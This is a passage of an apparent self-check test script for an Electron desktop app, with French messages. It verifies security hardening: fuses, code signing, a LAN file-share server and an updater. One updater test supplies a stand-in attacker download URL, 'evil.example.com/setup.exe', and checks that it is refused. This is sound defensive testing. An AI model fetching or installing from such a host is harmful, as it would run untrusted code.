    assert.ok(clipboardMgrSrc.includes("localSecrets.writeSealedJsonFile(getClipboardPath()"), "Historique du presse-papiers chiffré");
    assert.ok(clipboardMgrSrc.includes("CLIPBOARD_RETENTION_MS"), "Durée de vie de l'historique");
    assert.ok(mainSrc.includes("await refuseLaunchWhenElevated()") && mainSrc.includes("isElevated: () => isProcessElevated()"), "Lancements refusés en mode Administrateur");
    assert.ok(mainSrc.includes("WINDOWS_ELEVATED_RELAUNCH_COMMAND") && !mainSrc.includes("process.execPath.replace(/'/g"), "Relancement Administrateur sans chemin dans la commande");
    assert.ok(lanShareSrc.includes("srv.listen(0, host,") && !lanShareSrc.includes('srv.listen(0, "0.0.0.0"'), "Partage LAN lié à l'adresse LAN seulement");
    assert.ok(mainSrc.includes("ALLOWED_SQLITE_QUERIES"), "Requêtes SQLite limitées");
    assert.ok(mainSrc.includes("MACRO_RECORD_MAX_MS"), "Enregistrement de macro limité dans le temps");
    assert.ok(fs.readFileSync(path.join(root, "electron", "ipc", "system-ipc.cjs"), "utf8").includes("if (!listedPids.has(numPid))"), "Arrêt de processus limité aux ports listés");
    assert.ok(!/Stremio|M-Audio AIR|LG OLED/.test(mainSrc + fs.readFileSync(path.join(root, "src", "core", "actionCatalog.ts"), "utf8")), "Traces personnelles retirées");
    assert.ok(instSrc.includes("[FuseV1Options.RunAsNode]: false") && instSrc.includes("[FuseV1Options.OnlyLoadAppFromAsar]: true"), "Fuses Electron");
    logPass("Étape 2 : session et historique chiffrés, consentement Cloud, secrets retenus, icônes data:, mode Administrateur restreint, partage LAN, fuses");
  }

  // 4d. Clipboard adapter (electron/clipboard-async.cjs) against a fake Electron 44+ clipboard
  {
    const { createClipboardApi } = require("../electron/clipboard-async.cjs");
    class FakeItem {
      entries: Record<string, Blob>;
      constructor(entries: Record<string, Blob>) {
        this.entries = entries;
      }
      get types() {
        return Object.keys(this.entries);
      }
      async getType(t: string) {
        if (!(t in this.entries)) throw new Error("missing type");
        return this.entries[t];
      }
    }
    let store: FakeItem[] = [];
    const fakeClipboard = {
      read: async () => store,
      write: async (items: FakeItem[]) => {
        store = items;
      },
      readText: async () => (store[0] && store[0].entries["text/plain"] ? await store[0].entries["text/plain"].text() : ""),
      writeText: async (t: string) => {
        store = [new FakeItem({ "text/plain": new Blob([t], { type: "text/plain" }) })];
      },
      has: async (t: string) => store.some((i) => i.types.includes(t)),
      clear: () => {
        store = [];
      },
    };
    const fakeImage = (buf: Buffer) => ({ isEmpty: () => buf.length === 0, toPNG: () => buf, buf });
    const fakeNativeImage = { createFromBuffer: (buf: Buffer) => fakeImage(buf) };
    const api = createClipboardApi({ clipboard: fakeClipboard, nativeImage: fakeNativeImage, ClipboardItem: FakeItem });
    assert.equal(api.modern, true, "API asynchrone détectée");
    await api.writeText("Bonjour Kaona");
    assert.equal(await api.readText(), "Bonjour Kaona");
    assert.deepEqual(await api.formats(), ["text/plain"]);
    assert.equal(await api.readImage(), null, "Pas d'image : null");
    const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 9, 9]);
    await api.writeImage(fakeImage(png));
    assert.deepEqual(await api.formats(), ["image/png"]);
    assert.ok((await api.readImage()).buf.equals(png), "Image relue à l'identique");
    assert.ok((await api.readBuffer("image/png")).equals(png));
    assert.equal((await api.readBuffer("text/uri-list")).length, 0);
    store = [new FakeItem({ 'electron application/osclipboard;format="ExcludeClipboardContentFromMonitorProcessing"': new Blob([""]) })];
    assert.ok((await api.formats()).some((f: string) => /excludeclipboardcontent/i.test(f)), "Marqueur des gestionnaires de mots de passe visible");
    api.clear();
    assert.deepEqual(await api.formats(), []);
    const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    const ieSrc = fs.readFileSync(path.join(root, "electron", "integrations-engine.cjs"), "utf8");
    assert.ok(!/\bclipboard\.(readText|writeText|readImage|writeImage|availableFormats|readBuffer)\(/.test(mainSrc + ieSrc), "Plus aucun appel à l'ancienne API synchrone");
    logPass("Presse-papiers : adaptateur API asynchrone Electron 44+ (texte, image, formats, marqueurs confidentiels)");

    const instSrc = fs.readFileSync(path.join(root, "scripts", "build-windows-installer.mjs"), "utf8");
    assert.ok(
      instSrc.includes("[FuseV1Options.EnableEmbeddedAsarIntegrityValidation]: true") &&
        instSrc.includes('type: "INTEGRITY"') &&
        instSrc.includes('id: "ELECTRONASAR"') &&
        instSrc.indexOf("embedAsarIntegrity(newExe, outAsarPath)") < instSrc.indexOf("await flipFuses(newExe"),
      "Intégrité app.asar : empreinte embarquée avant l'activation du fuse"
    );
    // macOS and Linux builds: same fuses through scripts/apply-fuses.mjs.
    const fusesSrc = fs.readFileSync(path.join(root, "scripts", "apply-fuses.mjs"), "utf8");
    for (const opt of ["RunAsNode]: false", "EnableNodeOptionsEnvironmentVariable]: false", "EnableNodeCliInspectArguments]: false", "OnlyLoadAppFromAsar]: true", "EnableEmbeddedAsarIntegrityValidation]: integrity"]) {
      assert.ok(fusesSrc.includes(opt), "apply-fuses.mjs : " + opt);
    }
    assert.ok(fusesSrc.includes("ElectronAsarIntegrity"), "Intégrité app.asar écrite dans Info.plist (macOS)");
    const macSh = fs.readFileSync(path.join(root, "scripts", "build-macos-app.sh"), "utf8");
    const linuxSh = fs.readFileSync(path.join(root, "scripts", "build-linux-deb.sh"), "utf8");
    assert.ok(macSh.indexOf("apply-fuses.mjs\" macos") > 0 && macSh.indexOf("apply-fuses.mjs\" macos") < macSh.indexOf("codesign --force"), "macOS : fuses avant la signature");
    assert.ok(linuxSh.includes("apply-fuses.mjs\" linux") && linuxSh.indexOf("apply-fuses.mjs") < linuxSh.indexOf("dpkg-deb --build"), "Linux : fuses avant le paquet");
    // macOS notarization: hardened runtime with only the entitlements Electron needs.
    const ent = fs.readFileSync(path.join(root, "build", "entitlements.mac.plist"), "utf8");
    assert.ok(ent.includes("com.apple.security.cs.allow-jit") && ent.includes("com.apple.security.automation.apple-events"), "Droits macOS : JIT V8 et Apple Events");
    assert.ok(!ent.includes("disable-library-validation") && !ent.includes("device.camera") && !ent.includes("device.audio-input"), "Droits macOS : rien de plus");
    const notarizeSh = fs.readFileSync(path.join(root, "scripts", "sign-notarize-macos.sh"), "utf8");
    assert.ok(notarizeSh.includes("codesign --force --options runtime") && notarizeSh.includes("notarytool submit") && notarizeSh.includes("stapler staple"), "Signature Developer ID avec runtime renforcé, notarisation et agrafage");
    // Apple refused --deep (26/11): libraries in Versions/A/Libraries and ShipIt were left unsigned.
    assert.ok(notarizeSh.includes("deepest_first") && notarizeSh.includes('grep -q "^Mach-O"') && !/codesign[^\n]*--deep[^\n]*-s "\$ID"/.test(notarizeSh), "Chaque binaire Mach-O signé, du plus profond vers l'app, sans --deep");
    assert.ok(macSh.includes("sign-notarize-macos.sh\" \"$APP\" --sign-only"), "Build macOS : Developer ID + runtime renforcé si disponible");
    // bash 3.2 (macOS) reads a non-ASCII character right after $VAR as part of its name.
    for (const f of ["sign-notarize-macos.sh", "build-macos-app.sh", "build-linux-deb.sh"]) {
      const src = fs.readFileSync(path.join(root, "scripts", f), "utf8");
      assert.ok(!/\$[A-Za-z_][A-Za-z0-9_]*[^\x00-\x7F]/.test(src), f + " : écrire $" + "{VAR} devant un caractère non ASCII");
    }
    logPass("Intégrité app.asar : empreinte de l'en-tête embarquée dans l'exécutable, fuse activé ; fuses macOS et Linux branchés");
  }

  // 4e. LAN share service (electron/lan-share.cjs)
  {
    const { createLanShareService, LAN_SHARE_MAX_DOWNLOADS } = require("../electron/lan-share.cjs");
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "kw-lan-test-"));
    const sampleFile = path.join(tmpDir, "notes test.txt");
    fs.writeFileSync(sampleFile, "Kaona Wheel LAN test payload", "utf8");
    const toasts: unknown[] = [];
    const overlays: unknown[] = [];

    const noLanSvc = createLanShareService({
      getLocalLanIp: () => "127.0.0.1",
      openOverlayTool: (o: unknown) => overlays.push(o),
      broadcast: (_ch: string, p: unknown) => toasts.push(p),
      msgLocale: (fr: string) => fr,
    });
    assert.deepEqual(await noLanSvc.startEphemeralLanFileShare(tmpDir), { ok: false, error: "NOT_A_FILE" });
    assert.deepEqual(await noLanSvc.startEphemeralLanFileShare(sampleFile), { ok: false, error: "NO_LAN" });
    noLanSvc.close();

    // Use a non-127.0.0.1 loopback address (127.0.0.2) to exercise real HTTP serving locally.
    const svc = createLanShareService({
      getLocalLanIp: () => "127.0.0.2",
      openOverlayTool: (o: unknown) => overlays.push(o),
      broadcast: (_ch: string, p: unknown) => toasts.push(p),
      msgLocale: (fr: string) => fr,
    });
    try {
      const started = await svc.startEphemeralLanFileShare(sampleFile);
      assert.equal(started.ok, true);
      assert.ok(started.url.startsWith("http://127.0.0.2:"), "Serveur lié à l'IP renvoyée");
      assert.equal(overlays.length, 1);

      const badMethod = await fetch(started.url, { method: "POST" });
      assert.equal(badMethod.status, 405);
      const u = new URL(started.url);
      const badRoute = await fetch(`${u.origin}/other/x`);
      assert.equal(badRoute.status, 404);

      for (let i = 0; i < LAN_SHARE_MAX_DOWNLOADS; i += 1) {
        const res = await fetch(started.url);
        assert.equal(res.status, 200);
        assert.equal(res.headers.get("cache-control"), "no-store");
        assert.ok((res.headers.get("content-disposition") || "").includes("notes%20test.txt"));
        assert.equal(await res.text(), "Kaona Wheel LAN test payload");
      }

      // Let setImmediate(closeLanShareServerIfIdle) run after the last finish event.
      await new Promise((r) => setTimeout(r, 40));
      assert.equal(svc.getState().active, false, "Serveur fermé automatiquement après épuisement des téléchargements");
    } finally {
      svc.close();
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
    logPass("Partage LAN (electron/lan-share.cjs) : validation fichier, HTTP GET/404/405 et auto-fermeture validés");
  }

  // 4e-bis. LAN share limits: downloads in progress count,
  // an interrupted one frees its place, symbolic links are refused.
  {
    const http = require("node:http");
    const { createLanShareService, LAN_SHARE_MAX_DOWNLOADS } = require("../electron/lan-share.cjs");
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "kw-lan-limits-"));
    const bigFile = path.join(tmpDir, "big.bin");
    fs.writeFileSync(bigFile, Buffer.alloc(16 * 1024 * 1024, 7));
    const svc = createLanShareService({
      getLocalLanIp: () => "127.0.0.2",
      openOverlayTool: () => {},
      broadcast: () => {},
      msgLocale: (fr: string) => fr,
    });
    const held: any[] = [];
    // Opens a GET and keeps it paused (the response cannot finish).
    const openPaused = (url: string) =>
      new Promise<any>((resolve, reject) => {
        const req = http.get(url, (res: any) => {
          res.pause();
          resolve({ req, res });
        });
        req.on("error", reject);
      });
    try {
      const started = await svc.startEphemeralLanFileShare(bigFile);
      assert.equal(started.ok, true);
      for (let i = 0; i < LAN_SHARE_MAX_DOWNLOADS; i += 1) {
        const h = await openPaused(started.url);
        assert.equal(h.res.statusCode, 200);
        held.push(h);
      }
      const extra = await fetch(started.url);
      assert.equal(extra.status, 429, "téléchargements simultanés limités");
      await extra.text();
      const head = await fetch(started.url, { method: "HEAD" });
      assert.equal(head.status, 200, "HEAD (sonde d'un téléphone) toujours servi");
      // An interrupted download frees its place without being counted.
      const cut = held.pop();
      cut.req.destroy();
      await new Promise((r) => setTimeout(r, 80));
      const full = await fetch(started.url);
      assert.equal(full.status, 200, "Un téléchargement interrompu libère sa place");
      assert.equal((await full.arrayBuffer()).byteLength, 16 * 1024 * 1024);
      assert.equal(svc.getState().active, true);
      {
        let link = "";
        try {
          link = path.join(tmpDir, "lien.bin");
          fs.symlinkSync(bigFile, link, "file");
        } catch {
          link = ""; // Windows without the symlink privilege: case not testable here.
        }
        if (link) assert.deepEqual(await svc.startEphemeralLanFileShare(link), { ok: false, error: "NOT_A_FILE" }, "lien symbolique refusé");
      }
    } finally {
      for (const h of held) h.req.destroy();
      svc.close();
      await new Promise((r) => setTimeout(r, 20));
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
    const lanSrc = fs.readFileSync(path.join(root, "electron", "lan-share.cjs"), "utf8");
    assert.ok(lanSrc.includes("srv.maxConnections = LAN_SHARE_MAX_CONNECTIONS;") && lanSrc.includes("srv.headersTimeout = LAN_SHARE_HEADERS_TIMEOUT_MS;") && lanSrc.includes("srv.setTimeout(LAN_SHARE_IDLE_TIMEOUT_MS"), "connexions et délais bornés");
    logPass("Partage LAN : téléchargements en cours comptés, interruption non comptée, liens symboliques refusés, connexions bornées");
  }

  // 4f. Updater service (electron/updater.cjs)
  {
    const { createUpdaterService } = require("../electron/updater.cjs");
    const pkgVersion = JSON.parse(fs.readFileSync(path.join(root, "package.json"), "utf8")).version;
    const updater = createUpdaterService({
      app: { isPackaged: false },
      shell: { openPath: async () => "" },
      ROOT_DIR: root,
      APP_BOOT_VERSION: pkgVersion,
      APP_STARTED_AT: "2026-11-24T00:00:00.000Z",
      getDataDir: () => root,
      getLiveState: () => ({ isAdmin: false }),
      getProcessElevatedSnapshot: () => false,
      getHookProc: () => null,
      getDaemonReady: () => true,
      getIsQuitting: () => false,
      isTrustedUpdateApiHost: (u: URL) => u.hostname === "www.example.com",
      isTrustedUpdateHost: (u: URL) => u.hostname === "www.example.com",
      resolveUpdateAssetUrl: (u: string) => u,
      formatReleaseChangelog: () => "",
      readLatestAvailableVersion: () => pkgVersion,
      compareSemver: (a: string, b: string) => a.localeCompare(b),
      broadcast: () => {},
      msgLocale: (fr: string) => fr,
    });

    const info = updater.buildAppInfoPayload(false);
    assert.equal(info.version, pkgVersion);
    assert.equal(info.daemonReady, true);

    // Refuses missing URL
    const noUrlRes = await updater.downloadAndInstallUpdate();
    assert.equal(noUrlRes.ok, false);

    // Refuses untrusted host
    updater.setCachedRemoteReleaseForTest({
      downloadUrl: "https://evil.example.com/setup.exe",
      sha256: "a".repeat(64),
    });
    const badHostRes = await updater.downloadAndInstallUpdate();
    assert.equal(badHostRes.ok, false);

    // Refuses missing/invalid SHA-256 even on trusted host
    updater.setCachedRemoteReleaseForTest({
      downloadUrl: "https://www.example.com/downloads/setup.exe",
      sha256: "invalid-sha",
    });
    const badShaRes = await updater.downloadAndInstallUpdate();
    assert.equal(badShaRes.ok, false);

    logPass("Mises à jour OTA (electron/updater.cjs) : payload appInfo, blocage hôte non autorisé et SHA-256 obligatoire validés");
    // Non-regression: mixed answer (Microsoft Store catalog link + kaona-api platforms) must
    // pick the direct installer and never surface "Untrusted update download host."
    {
      const usig = require("../electron/update-signature.cjs");
      const { Readable } = require("node:stream");
      const { KAONA_UPDATER_CHECK_ENDPOINT } = require("../electron/updater.cjs");
      assert.equal(KAONA_UPDATER_CHECK_ENDPOINT, "https://api.example.com/v1/updates/wheel/check");
      const filesBase = "https://api.example.com/v1/updates/wheel/files/";
      const winFile = "KaonaWheel_9.0.0_windows-x86_64.exe";
      const macFile = "KaonaWheel_9.0.0_darwin-aarch64.zip";
      const winSha = "b".repeat(64);
      const macSha = "c".repeat(64);
      const store = "https://get.microsoft.com/installer/download/9XXXX?referrer=appbadge&mode=direct";
      const mixed = {
        latestVersion: "9.0.0",
        files: [{ platform: "windows", url: store, sha256: null }],
        catalogFiles: { windows: store, macos: store },
        platformsList: [{ id: "windows", url: store }],
        platforms: {
          "windows-x86_64": { file: winFile, signature: `sha256:${winSha}`, sha256: winSha, version: "9.0.0" },
          "darwin-aarch64": { file: macFile, signature: `sha256:${macSha}`, sha256: macSha, version: "9.0.0" },
        },
      };
      const run = async (platform: string, arch: string, payload: any) => {
        const reqs: string[] = [];
        const httpsModule = {
          get(url: string, _o: unknown, cb: (res: any) => void) {
            reqs.push(url);
            const req: any = { on: () => req, destroy: () => {} };
            setImmediate(() => {
              const res: any = Readable.from([Buffer.from(JSON.stringify(payload))]);
              res.statusCode = 200;
              res.headers = {};
              cb(res);
            });
            return req;
          },
        };
        const desc = (k: string) => Object.getOwnPropertyDescriptor(process, k)!;
        const [dp, da] = [desc("platform"), desc("arch")];
        Object.defineProperty(process, "platform", { value: platform });
        Object.defineProperty(process, "arch", { value: arch });
        try {
          const u = createUpdaterService({
            app: { isPackaged: false }, shell: { openPath: async () => "" }, ROOT_DIR: root, APP_BOOT_VERSION: "2.5.9",
            APP_STARTED_AT: "x", getDataDir: () => root, getLiveState: () => ({}), getProcessElevatedSnapshot: () => false,
            getHookProc: () => null, getDaemonReady: () => true, getIsQuitting: () => true,
            isTrustedUpdateApiHost: (x: URL) => x.protocol === "https:" && ["api.example.com", "www.example.com"].includes(x.hostname),
            isTrustedUpdateHost: (x: URL) => usig.isTrustedUpdateDownloadUrl(x),
            resolveUpdateAssetUrl: (x: string) => x, formatReleaseChangelog: () => "", readLatestAvailableVersion: () => "2.5.9",
            compareSemver: (a: string, b: string) => { const pa = a.split(".").map(Number), pb = b.split(".").map(Number); for (let i = 0; i < 3; i++) if (pa[i] !== pb[i]) return pa[i] > pb[i] ? 1 : -1; return 0; },
            broadcast: () => {}, msgLocale: (fr: string) => fr, httpsModule, storeManaged: false,
          });
          const rel = await u.fetchRemoteReleaseInfo();
          return { rel, reqs, dl: await u.downloadAndInstallUpdate() };
        } finally {
          Object.defineProperty(process, "platform", dp);
          Object.defineProperty(process, "arch", da);
        }
      };
      const w = await run("win32", "x64", mixed);
      assert.ok(w.reqs[0].startsWith("https://api.example.com/v1/updates/wheel/check?"), "Endpoint direct interrogé en premier");
      assert.equal(w.rel.downloadUrl, filesBase + winFile);
      assert.equal(w.rel.sha256, winSha);
      assert.ok(!/Untrusted|non autoris/i.test(String(w.dl.error || "")), `Hôte accepté : ${w.dl.error}`);
      const m = await run("darwin", "arm64", mixed);
      assert.equal(m.rel.downloadUrl, filesBase + macFile);
      assert.equal(m.rel.sha256, macSha);
      assert.ok(!/Untrusted|non autoris/i.test(String(m.dl.error || "")), `Hôte accepté : ${m.dl.error}`);
      // Store link only: never kept as a download URL.
      const onlyStore = await run("win32", "x64", { latestVersion: "9.0.0", catalogFiles: { windows: store }, files: [{ platform: "windows", url: store }] });
      assert.equal(onlyStore.rel.downloadUrl, "");
      assert.ok(!onlyStore.reqs.some((r: string) => r.includes("get.microsoft.com")));
      // Direct endpoint shape (top-level url + signature "sha256:…").
      const top = await run("win32", "x64", { latestVersion: "9.0.0", url: filesBase + winFile, signature: `sha256:${winSha}` });
      assert.equal(top.rel.downloadUrl, filesBase + winFile);
      assert.equal(top.rel.sha256, winSha);
      logPass("Mises à jour : réponse mixte (lien Store + kaona-api) → installeur direct Windows/macOS, jamais « Untrusted update download host »");
    }
  }

  // 4g. Clipboard manager (electron/clipboard-manager.cjs)
  {
    const { dropExpiredClipboardItems, createClipboardStore, CLIPBOARD_RETENTION_MS } = require("../electron/clipboard-manager.cjs");
    const now = Date.now();
    const kept = dropExpiredClipboardItems(
      [
        { id: "1", text: "recent", copiedAt: new Date(now - 60_000).toISOString(), pinned: false },
        { id: "2", text: "expired", copiedAt: new Date(now - CLIPBOARD_RETENTION_MS - 60_000).toISOString(), pinned: false },
        { id: "3", text: "pinned-old", copiedAt: new Date(now - CLIPBOARD_RETENTION_MS * 3).toISOString(), pinned: true },
      ],
      now
    );
    assert.deepEqual(
      kept.map((x: { id: string }) => x.id),
      ["1", "3"],
      "Rétention 24h : seuls les récents et les épinglés sont conservés"
    );

    let writes = 0;
    const store = createClipboardStore({
      getClipboardPath: () => path.join(root, "tmp-unused.json"),
      localSecrets: {
        writeSealedJsonFile: () => {
          writes += 1;
        },
      },
      safeStorage: null,
      nativeImage: null,
    });
    store.persistClipboardHistory([{ id: "1" }], false);
    assert.equal(writes, 0, "Aucune écriture avant clipboardHistoryLoaded");
    store.persistClipboardHistory([{ id: "1" }], true);
    assert.equal(writes, 1, "Écriture autorisée après chargement");

    logPass("Gestionnaire presse-papiers (electron/clipboard-manager.cjs) : rétention 24h et garde-fou pré-chargement validés");
  }

  // 4h. Installer quit request (electron/installer-quit.cjs)
  {
    const { watchInstallerQuitRequest, QUIT_REQUEST_FILE } = require("../electron/installer-quit.cjs");
    const tmpQuit = fs.mkdtempSync(path.join(os.tmpdir(), "kw-quit-"));
    const requestPath = path.join(tmpQuit, QUIT_REQUEST_FILE);
    assert.equal(watchInstallerQuitRequest({ dataDir: tmpQuit, onQuit: () => {}, platform: "darwin" }), null, "Hors Windows : rien n'est surveillé");
    // A request left by an earlier setup run must not quit a fresh launch.
    fs.writeFileSync(requestPath, "setup");
    let quits = 0;
    const watcher = watchInstallerQuitRequest({ dataDir: tmpQuit, onQuit: () => quits++, platform: "win32" });
    assert.ok(watcher, "Surveillance démarrée");
    assert.ok(!fs.existsSync(requestPath), "Demande périmée effacée au démarrage");
    fs.writeFileSync(path.join(tmpQuit, "other.json"), "{}");
    await new Promise((r) => setTimeout(r, 150));
    assert.equal(quits, 0, "Un autre fichier ne déclenche rien");
    fs.writeFileSync(requestPath, "setup");
    for (let i = 0; i < 40 && quits === 0; i++) await new Promise((r) => setTimeout(r, 50));
    fs.rmSync(requestPath, { force: true });
    await new Promise((r) => setTimeout(r, 150));
    watcher.close();
    fs.rmSync(tmpQuit, { recursive: true, force: true });
    assert.equal(quits, 1, "La demande de l'installeur déclenche un seul arrêt");
    logPass("Arrêt propre demandé par l'installeur (electron/installer-quit.cjs) : demande périmée ignorée, un seul arrêt, aucun taskkill");
  }

  // 4h-bis. Microsoft Store (MSIX) build: updater off, Settings, manifest, writes
  {
    const { createUpdaterService, isWindowsStoreBuild } = require("../electron/updater.cjs");
    // Detection: process.windowsStore, else the read-only WindowsApps folder.
    assert.equal(isWindowsStoreBuild({ proc: { platform: "win32", windowsStore: true, execPath: "C:\\x\\Kaona Wheel.exe" } }), true);
    assert.equal(
      isWindowsStoreBuild({ proc: { platform: "win32", execPath: "C:\\Program Files\\WindowsApps\\Kaonaya.KaonaWheel_2.5.10.0_x64__abc123\\app\\Kaona Wheel.exe" } }),
      true,
      "Repli : dossier WindowsApps du paquet"
    );
    assert.equal(isWindowsStoreBuild({ proc: { platform: "win32", execPath: "C:\\Users\\u\\AppData\\Local\\Programs\\Kaona Wheel\\Kaona Wheel.exe" } }), false, "Build NSIS : pas Store");
    assert.equal(isWindowsStoreBuild({ proc: { platform: "darwin", windowsStore: true, execPath: "/Applications/Kaona Wheel.app" } }), false);

    const pkgVersion = JSON.parse(fs.readFileSync(path.join(root, "package.json"), "utf8")).version;
    const makeUpdater = (storeManaged: boolean, counter: { requests: number }) =>
      createUpdaterService({
        app: { isPackaged: true },
        shell: { openPath: async () => { counter.requests++; return ""; } },
        ROOT_DIR: root,
        APP_BOOT_VERSION: pkgVersion,
        APP_STARTED_AT: "2026-11-27T00:00:00.000Z",
        getDataDir: () => os.tmpdir(),
        getLiveState: () => ({ isAdmin: false }),
        getProcessElevatedSnapshot: () => false,
        getHookProc: () => null,
        getDaemonReady: () => true,
        getIsQuitting: () => false,
        isTrustedUpdateApiHost: () => true,
        isTrustedUpdateHost: () => true,
        resolveUpdateAssetUrl: (u: string) => u,
        formatReleaseChangelog: () => "",
        readLatestAvailableVersion: () => pkgVersion,
        compareSemver: (a: string, b: string) => a.localeCompare(b, "en", { numeric: true }),
        broadcast: () => {},
        msgLocale: (_fr: string, en: string) => en,
        // Every request goes through httpsModule: count them, never reach the network.
        httpsModule: {
          get: () => {
            counter.requests++;
            throw new Error("network blocked in check.mts");
          },
        },
        storeManaged,
      });
    const fakeIpc = () => {
      const handlers = new Map<string, (...a: unknown[]) => unknown>();
      return { handlers, handle: (ch: string, fn: (...a: unknown[]) => unknown) => handlers.set(ch, fn) };
    };
    const realSetTimeout = globalThis.setTimeout;
    let timers = 0;
    // @ts-expect-error test double: count the background check, run nothing
    globalThis.setTimeout = () => { timers++; return 0; };
    try {
      // Store build: three IPC handlers called directly, plus a cached download URL.
      const store = { requests: 0 };
      const upd = makeUpdater(true, store);
      const ipc = fakeIpc();
      upd.registerUpdaterIpc(ipc);
      assert.equal(timers, 0, "MSIX : aucune vérification en arrière-plan programmée");
      assert.deepEqual([...ipc.handlers.keys()].sort(), ["system:checkUpdates", "system:downloadAndInstallUpdate", "system:getAppInfo"]);
      upd.setCachedRemoteReleaseForTest({ latestVersion: "99.0.0", downloadUrl: "https://api.example.com/v1/updates/wheel/files/x.exe", sha256: "a".repeat(64) });
      const info = (await ipc.handlers.get("system:getAppInfo")!()) as { storeManaged: boolean };
      const checked = (await ipc.handlers.get("system:checkUpdates")!()) as { storeManaged: boolean; checkedAt?: string };
      const dl = (await ipc.handlers.get("system:downloadAndInstallUpdate")!()) as { ok: boolean; storeManaged?: boolean };
      await upd.fetchRemoteReleaseInfo();
      assert.equal(info.storeManaged, true, "MSIX : getAppInfo signale storeManaged");
      assert.equal(checked.storeManaged, true);
      assert.equal(checked.checkedAt, undefined, "MSIX : aucune vérification annoncée");
      assert.equal(dl.ok, false);
      assert.equal(dl.storeManaged, true, "MSIX : téléchargement refusé");
      assert.equal(store.requests, 0, "MSIX : 0 requête réseau de mise à jour, 0 installeur ouvert");

      // Same calls in the direct-download build: the counter does see the requests.
      const direct = { requests: 0 };
      const updDirect = makeUpdater(false, direct);
      const ipcDirect = fakeIpc();
      updDirect.registerUpdaterIpc(ipcDirect);
      assert.equal(timers, 1, "Build NSIS : vérification en arrière-plan gardée");
      const directInfo = (await ipcDirect.handlers.get("system:checkUpdates")!()) as { storeManaged: boolean };
      assert.equal(directInfo.storeManaged, false);
      assert.ok(direct.requests > 0, "Build NSIS : le compteur voit bien les requêtes");
    } finally {
      globalThis.setTimeout = realSetTimeout;
    }

    // Package manifest (same layout and identity rules as Kaona Files).
    const { buildAppxManifest, msixVersion, MSIX_DEFAULTS } = await import("./build-msix.mjs");
    assert.equal(msixVersion("2.5.10"), "2.5.10.0");
    assert.throws(() => msixVersion("2.70000.0"));
    const manifest = buildAppxManifest({ version: pkgVersion });
    assert.ok(manifest.includes('<Identity Name="Kaonaya.KaonaWheel"') && manifest.includes('Publisher="CN=Kaonaya"'), "MSIX : identité Kaonaya.KaonaWheel / CN=Kaonaya");
    assert.ok(manifest.includes("<PublisherDisplayName>Kaonaya</PublisherDisplayName>"));
    assert.ok(manifest.includes(`Version="${msixVersion(pkgVersion)}"`) && manifest.includes('ProcessorArchitecture="x64"'));
    assert.equal((manifest.match(/Capability Name=/g) || []).length, 1, "MSIX : une seule capacité");
    assert.ok(manifest.includes('<rescap:Capability Name="runFullTrust"/>'));
    // une seule extension, la tâche de démarrage, désactivée par défaut (l'utilisateur l'active dans Paramètres Windows).
    assert.equal((manifest.match(/<uap5:Extension /g) || []).length, 1, "MSIX : une seule extension");
    assert.match(manifest, /Category="windows\.startupTask"/, "MSIX : tâche de démarrage déclarée");
    assert.match(manifest, /<uap5:StartupTask [^>]*Enabled="false"/, "MSIX : tâche de démarrage désactivée par défaut");
    assert.ok(!/<desktop:Extension|<uap:Extension|windows\.protocol|windows\.fileTypeAssociation/i.test(manifest), "MSIX : ni protocole, ni association de fichiers");
    assert.ok(manifest.includes('Executable="app\\Kaona Wheel.exe"') && manifest.includes('EntryPoint="Windows.FullTrustApplication"'));
    assert.equal(MSIX_DEFAULTS.publisherDisplayName, "Kaonaya");
    const overridden = buildAppxManifest({ version: pkgVersion, identityName: "12345Kaonaya.KaonaWheel", publisher: "CN=ABCD-1234" });
    assert.ok(overridden.includes('Name="12345Kaonaya.KaonaWheel"') && overridden.includes('Publisher="CN=ABCD-1234"'), "MSIX : identité Partner Center par variable d'environnement");
    for (const f of ["StoreLogo", "Square44x44Logo", "SmallTile", "Square150x150Logo", "Wide310x150Logo", "LargeTile"]) {
      for (const suffix of ["", ".scale-200"]) {
        assert.ok(fs.existsSync(path.join(root, "build", "appx", `${f}${suffix}.png`)), `build/appx/${f}${suffix}.png présent`);
      }
    }
    const msixSrc = fs.readFileSync(path.join(root, "scripts", "build-msix.mjs"), "utf8");
    assert.ok(msixSrc.includes("stageWindowsApp(path.join(layoutDir, \"app\"), { forStore: true })"), "MSIX : même préparation que NSIS, sans toucher à l'installation locale");
    assert.ok(!/signtool|Import-PfxCertificate|certutil/i.test(msixSrc.replace(/^\/\/.*$/gm, "")), "MSIX : aucun certificat signé ni installé par le script");
    const instSrcMsix = fs.readFileSync(path.join(root, "scripts", "build-windows-installer.mjs"), "utf8");
    const stageFn = instSrcMsix.slice(instSrcMsix.indexOf("export async function stageWindowsApp"), instSrcMsix.indexOf("\nasync function main()"));
    assert.ok(stageFn.length > 500 && !stageFn.includes("stopRunningInstances") && !stageFn.includes("LOCALAPPDATA"), "MSIX : la préparation n'arrête aucune instance et ne copie rien dans l'installation locale");

    // Writable state: userData only, never the (read-only) package folder.
    const mainMsix = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    const dataDirFn = mainMsix.slice(mainMsix.indexOf("function getDataDir()"), mainMsix.indexOf("function getConfigPath()"));
    assert.ok(dataDirFn.includes('app.getPath("userData")') && /app\.isPackaged\s*\?\s*path\.join\(process\.env\.LOCALAPPDATA/.test(dataDirFn), "MSIX : données dans userData, repli LOCALAPPDATA (jamais le dossier du paquet)");
    assert.equal(require("../electron/default-config.cjs").DEFAULT_CONFIG?.settings?.launchAtStartup ?? false, false, "Démarrage auto désactivé par défaut");

    // Settings: Store wording in the 15 languages, no check / install button.
    for (const loc of SUPPORTED_LOCALES) {
      assert.ok(t(loc, "settings.storeManaged").includes("Microsoft Store"), `settings.storeManaged traduit (${loc})`);
    }
    assert.equal(t("en", "settings.storeManaged"), "Updated by the Microsoft Store");
    assert.equal(t("fr", "settings.storeManaged"), "Mis à jour par le Microsoft Store");
    const dashSrc = fs.readFileSync(path.join(root, "src", "components", "StudioDashboard.tsx"), "utf8");
    assert.ok(dashSrc.includes("const isStoreBuild = appInfo?.storeManaged === true;"));
    const checkBtnAt = dashSrc.indexOf('<span>{t(locale, "settings.checkUpdates")}</span>');
    const guardAt = dashSrc.lastIndexOf("{!isStoreBuild && (", checkBtnAt);
